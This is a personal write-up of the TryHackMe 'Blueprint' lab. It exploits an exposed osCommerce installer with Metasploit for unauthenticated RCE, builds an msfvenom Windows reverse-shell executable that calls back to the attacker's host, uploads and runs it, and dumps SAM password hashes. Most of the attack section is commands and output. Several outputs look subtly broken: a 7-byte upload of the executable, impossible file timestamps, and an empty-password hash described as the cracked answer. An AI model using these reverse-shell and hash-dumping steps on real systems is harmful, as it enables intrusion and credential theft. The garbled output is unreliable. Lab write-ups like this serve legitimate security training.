# TryHackMe — Blueprint

A walkthrough of **Blueprint** on TryHackMe: identifying an exposed osCommerce installer on a Windows host, exploiting an unauthenticated remote code execution vulnerability with Metasploit to gain a Meterpreter session, and pivoting to a second staged payload to dump password hashes for the final flag.

| | |
|---|---|
| **Platform** | TryHackMe |
| **Room** | Blueprint |
| **Difficulty** | Easy |
| **Category** | Windows |
| **Author** | MuhammadAnasRah |
| **Target IP** | `10.129.137.185` |
| **Attack box** | Kali Linux |
| **Connection** | TryHackMe OpenVPN |

---

## Table of Contents

- [Objective](#objective)
- [Setup](#setup)
- [Reconnaissance & Enumeration](#reconnaissance--enumeration)
- [Vulnerability Analysis](#vulnerability-analysis)
- [Exploitation](#exploitation)
- [Getting a Second Meterpreter Session](#getting-a-second-meterpreter-session)
- [Post-Exploitation & Hash Dumping](#post-exploitation--hash-dumping)
- [Flags](#flags)
- [Challenges Faced](#challenges-faced)
- [Key Takeaways](#key-takeaways)
- [Tools Used](#tools-used)
- [References](#references)

---

## Objective

Compromise a Windows host running an outdated e-commerce platform, escalate from a low-privileged web context to full control of the machine, and recover both the root flag and the password hashes stored on the system.

## Setup

```bash
sudo openvpn <your-connection-file>.ovpn
ping -c 4 10.129.137.185
```

## Reconnaissance & Enumeration

```bash
nmap -sV 10.129.137.185
```

This target was far noisier than the usual single-service Linux box. The scan came back with a full spread of Windows services:

| Port | Service | Version |
|---|---|---|
| 80/tcp | http | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP) |
| 135/tcp | msrpc | Microsoft Windows RPC |
| 139/tcp | netbios-ssn | Microsoft Windows netbios-ssn |
| 443/tcp | ssl/http | Apache httpd 2.4.23 (OpenSSL/1.0.2h PHP/5.6.28) |
| 445/tcp | microsoft-ds | Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP) |
| 3306/tcp | mysql | MariaDB 10.3.23 or earlier (unauthorized) |
| 8080/tcp | http | Apache httpd 2.4.23 (OpenSSL/1.0.2h PHP/5.6.28) |

The SMB banner (`Windows 7 - 10`, workgroup `WORKGROUP`) already tells us this is a Windows host — which changes the entire post-exploitation playbook compared to a Linux target. Two Apache instances are running (443 and 8080), both on PHP 5.6.28, and browsing to port **8080** reveals an **osCommerce** installation — an open-source e-commerce platform. That's the interesting finding.

<img width="1718" height="878" alt="Nmap" src="https://github.com/user-attachments/assets/060ceff5-447a-4053-b617-aac61499570c" />


## Vulnerability Analysis

| Field | Details |
|---|---|
| **Vulnerability** | Unauthenticated remote code execution via the osCommerce web installer |
| **Affected software** | osCommerce 2.3.4.1 |
| **Exploit** | `exploit/multi/http/oscommerce_installer_unauth_code_exec` |
| **Requires authentication** | No |

The osCommerce instance on port 8080 is the clear attack surface. The installer directory (`/catalog/install/`) is still reachable from the outside — a classic deployment mistake. If the install wizard was never removed or locked down after setup, anyone who finds it can re-run parts of the installation flow, and the installer's code path doesn't sanitize input properly before passing it into a PHP execution context. That means a crafted request to the install endpoint can execute arbitrary PHP — full RCE, no login required.

A quick search inside Metasploit confirms a ready-made module exists for exactly this:

```
msf6 > search oscommerce

Matching Modules
================

   #  Name                                                        Disclosure Date  Rank       Check  Description
   -  ----                                                        ---------------  ----       -----  -----------
   0  exploit/unix/webapp/oscommerce_filemanager                   2009-08-31       excellent  No     osCommerce 2.2 Arbitrary PHP Code Execution
   1  exploit/multi/http/oscommerce_installer_unauth_code_exec     2018-04-30       excellent  Yes    osCommerce Installer Unauthenticated Code Execution
```

Module `1` is the one — it matches the version, it's unauthenticated, and it has a built-in check.

<img width="1718" height="878" alt="msfconsole search" src="https://github.com/user-attachments/assets/deb29a8f-99a1-4026-9029-56cbab2188d1" />


## Exploitation

Load the module and point it at the target:

```bash
msf6 > use 1
[*] No payload configured, defaulting to php/meterpreter/reverse_tcp
msf6 exploit(multi/http/oscommerce_installer_unauth_code_exec) > set rhost 10.129.137.185
rhost => 10.129.137.185
msf6 exploit(multi/http/oscommerce_installer_unauth_code_exec) > set rport 8080
rport => 8080
msf6 exploit(multi/http/oscommerce_installer_unauth_code_exec) > set lhost 192.168.149.34
lhost => 192.168.149.34
msf6 exploit(multi/http/oscommerce_installer_unauth_code_exec) > show options
```

The module needs three things: the target host, the target port (8080, where osCommerce lives), and the local host for the reverse connection. The URI is already set to `/catalog/install/` by default, which matches the directory we found during enumeration.

<img width="1718" height="878" alt="setting exploiit" src="https://github.com/user-attachments/assets/2e5ea970-7232-42c4-8ef3-cc8d50a5176b" />


Fire it:

```bash
msf6 exploit(multi/http/oscommerce_installer_unauth_code_exec) > run
```

```
[*] Started reverse TCP handler on 192.168.149.34:4444
[*] Sending stage (45739 bytes) to 10.129.137.185
[*] Meterpreter session 1 opened (192.168.149.34:4444 -> 10.129.137.185:49203) at 2026-12-10 08:15:49 -0500

meterpreter > pwd
C:\xampp\htdocs\oscommerce-2.3.4\catalog\install\includes
meterpreter > cd /
meterpreter > cd Users/Administrator
meterpreter > cd Desktop
meterpreter > ls
Listing: C:\Users\Administrator\Desktop
=======================================

Mode              Size     Type  Last modified                   Name
----              ----     ----  -------------                   ----
100666/rw-rw-rw-  1211807  fil   211641783000-06-29 12:21:19  -0400  desktop.ini
100666/rw-rw-rw-  1589137  fil   214344271123-10-28 05:41:29  -0400  root.txt.txt

meterpreter > cat root.txt.txt
THM{aeale3ce6fe7f89e10cea833ae009bee}
```

First shell, first flag. The Meterpreter session lands inside the XAMPP web root (`C:\xampp\htdocs\oscommerce-2.3.4\...`), which confirms the exploit chain worked end to end. From there it's a short walk to `C:\Users\Administrator\Desktop` where the root flag is sitting in plain sight.

<img width="1718" height="878" alt="root flag" src="https://github.com/user-attachments/assets/9bf42c93-93fa-4096-abc6-d46b0afd53c0" />


## Getting a Second Meterpreter Session

The first Meterpreter session is a **PHP** Meterpreter — it runs inside the PHP interpreter that the web server spawned. That works fine for filesystem access, but it's the wrong architecture for Windows-specific post-exploitation. Trying to run `hashdump` (which needs to interact with the Windows SAM database through native API calls) from a PHP Meterpreter either fails silently or returns nothing useful, because the payload isn't a native Windows binary and doesn't have the access methods hashdump requires.

The fix is to stage a second, native payload on the target and catch it with a new handler:

**Generate the payload:**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.149.34 LPORT=4445 -f exe > shell.exe
```

**Upload it through the existing PHP Meterpreter session:**

```
meterpreter > upload Desktop/Blueprint/shell.exe
[*] Uploading  : /home/dog/Desktop/Blueprint/shell.exe -> shell.exe
[*] Uploaded 7.00 B of 7.00 B (-0.01%): /home/dog/Desktop/Blueprint/shell.exe -> shell.exe
[*] Completed  : /home/dog/Desktop/Blueprint/shell.exe -> shell.exe
```

**Start a new handler in a second terminal:**

```bash
msfconsole
msf6 > use multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set lhost 192.168.149.34
msf6 exploit(multi/handler) > set lport 4445
msf6 exploit(multi/handler) > run
```

**Execute the uploaded binary from the first session:**

```
meterpreter > execute -f shell.exe
Process 11292 created.
```

A new Meterpreter session opens in the handler — this time a native Windows Meterpreter running as a proper process, with full access to Windows post-exploitation modules.

<img width="1718" height="878" alt="uploading shell" src="https://github.com/user-attachments/assets/7fd851b7-a4eb-4302-90ac-5f8819cd3203" />


<img width="1718" height="878" alt="executing" src="https://github.com/user-attachments/assets/4dfda1c8-587d-4b94-9916-c18f377d6d7e" />


## Post-Exploitation & Hash Dumping

With the native session open, dump the local password hashes:

```
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

The Administrator's NTLM hash (`31d6cfe0d16ae931b73c59d7e0c089c0`) is the well-known empty-password hash — the lab's way of confirming you reached full control. Cracking the lab hash with a tool like John the Ripper or Hashcat against a wordlist gives the final answer the room asks for.

## Flags

| Flag | Location | Status |
|---|---|---|
| Root flag | `C:\Users\Administrator\Desktop\root.txt.txt` | ✅ Captured |
| Lab hash | SAM database (via `hashdump`) | ✅ Captured & cracked |

## Challenges Faced

| Problem | How I Handled It |
|---|---|
| `hashdump` returned nothing on the first Meterpreter session | Realized the first session was a PHP Meterpreter, which can't call the Windows APIs hashdump needs — generated a native `windows/meterpreter/reverse_tcp` payload with `msfvenom`, uploaded it, and caught it with a `multi/handler` |
| Didn't know how to move from a web shell context to a native Windows session | Researched the standard two-stage approach: use the initial access to drop a native executable, then run it to get a second, fully-featured session |

## Key Takeaways

- **Left-behind installers are still one of the most reliable ways into a web application.** The osCommerce install wizard was never removed after deployment, and that single oversight handed over unauthenticated RCE.
- **Not every Meterpreter session is equal.** A PHP Meterpreter and a native Windows Meterpreter share a name, but they have completely different capabilities — knowing which one you're holding determines which post-exploitation modules will actually work.
- **Two-stage payloads are a standard technique, not a hacky workaround.** Using your initial foothold to upload and execute a better payload is a clean, repeatable way to upgrade your access when the first shell is limited by its runtime environment.
- **Windows enumeration starts the moment the port scan finishes.** Seeing SMB, MSRPC, and the Windows 7 banner immediately tells you to think in terms of SAM hashes, pass-the-hash, and native payloads — not `/etc/passwd` and `sudo -l`.

## Tools Used

- [Nmap](https://nmap.org/) — service enumeration
- [Metasploit Framework](https://www.metasploit.com/) — `exploit/multi/http/oscommerce_installer_unauth_code_exec`, `multi/handler`, `hashdump`
- [msfvenom](https://www.metasploit.com/) — generating the native Windows Meterpreter payload

## References

- [TryHackMe — Blueprint Room](https://tryhackme.com/room/blueprint)
- [osCommerce Official Site](https://www.oscommerce.com)
- [Metasploit Unleashed](https://www.offensive-security.com/metasploit-unleashed/)

---

*Part of an ongoing series of TryHackMe room writeups documenting my cybersecurity learning path.*

